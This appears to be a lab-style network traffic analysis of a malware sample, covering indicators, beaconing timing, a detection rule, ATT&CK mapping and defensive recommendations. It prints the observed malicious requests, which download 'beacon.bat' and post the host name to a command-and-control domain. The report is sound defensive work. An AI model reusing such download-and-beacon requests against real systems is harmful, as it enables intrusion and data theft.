\# Sample 5 – Network Traffic Analysis



\## 1. Investigation Overview



This investigation examined suspicious network activity associated with sample5.exe and its child process beacon.bat.



The analysis focused on outbound connections, repeated HTTP POST requests and potential command-and-control communication.



\## 2. Network Indicators



| Indicator | Value |

|---|---|

| Domain | bababa10la.cn |

| External IP | 51.102.10.19 |

| Port | 1382 |

| Additional ports | 80, 443 |

| ASN | XplorIta Cloud Services |



\## 3. Observed HTTP Activity



Initial request:



GET http://bababa10la.cn:1382/zz89j3uf



Additional request:



GET https://bababa10la.cn/beacon.bat



Repeated communication:



POST https://bababa10la.cn/keep-alive?hostname=WK102



The repeated POST requests were associated with beacon.bat (PID 1702).



\## 4. Network Behaviour



The supplied network logs showed repeated outbound connections from 10.10.15.12 to 51.102.10.19.



Observed characteristics:



\- Destination port: 443

\- Connection size: 97 bytes

\- Frequency: 30 minutes

\- Duration: 09:00–21:00



The regular timing and consistent payload size are consistent with automated beaconing behaviour.



\## 5. Detection Engineering



A behavioural detection rule was successfully validated in PicoSecure.



| Field | Value |



| Log source | Sysmon Event Logs |

| Event category | Network Connections |

| Remote IP | Any |

| Remote Port | Any |

| Size | 97 bytes |

| Frequency | 1800 seconds |

| ATT\&CK tactic | TA0011 – Command and Control |



The rule focuses on communication characteristics rather than fixed network indicators.



\## 6. MITRE ATT\&CK Mapping



\- TA0011 – Command and Control

\- T1071.001 – Web Protocols

\- T1105 – Ingress Tool Transfer



These are candidate mappings based on the observed network and download behaviour.



\## 7. Defensive Recommendations



1\. Investigate periodic outbound connections.

2\. Correlate network events with process execution telemetry.

3\. Review downloaded scripts and executable files.

4\. Monitor unusual outbound HTTP and HTTPS communication.

5\. Apply appropriate egress filtering.

6\. Investigate suspicious beaconing patterns.



\## 8. Conclusion



The investigation identified a regular outbound communication pattern consistent with beaconing.



Behaviour-based detection offers resilience against changes to attacker IP addresses and ports. Further endpoint and network evidence is required to confirm malicious command-and-control activity.



